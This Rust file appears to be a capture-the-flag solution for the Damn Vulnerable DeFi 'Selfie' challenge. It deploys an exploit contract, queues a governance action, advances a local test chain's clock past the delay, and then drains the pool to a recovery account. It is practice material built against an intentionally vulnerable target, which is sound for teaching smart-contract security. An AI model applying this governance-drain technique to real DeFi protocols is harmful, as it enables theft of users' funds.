//! Damn Vulnerable DeFi — Selfie.
//!
//! Empty the pool into the recovery account through its own governance.

use alloy::providers::Provider as _;
use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::selfie::*;

alloy::sol!(
    #[sol(rpc)]
    SelfieExploit,
    "out/DvdSelfie.sol/SelfieExploit.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let pool = SelfiePool::new(target.address, provider.clone());
        let governance = pool.governance().call().await?;

        let setup = crate::clanker::roles()?;
        let exploit = SelfieExploit::deploy(setup.provider().clone()).await?;
        exploit
            .attack(target.address, target.token, governance, target.recovery)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;

        // The action waits for the governance delay to pass.
        let delay = SimpleGovernance::new(governance, provider.clone())
            .getActionDelay()
            .call()
            .await?;
        provider
            .raw_request::<_, i64>(
                "anvil_increaseTime".into(),
                (delay.to::<u64>() + 1,),
            )
            .await?;
        provider.raw_request::<_, ()>("anvil_mine".into(), (1u64,)).await?;
        exploit.finish().from(offender.address()).send().await?.watch().await?;
        Ok(())
    }
}
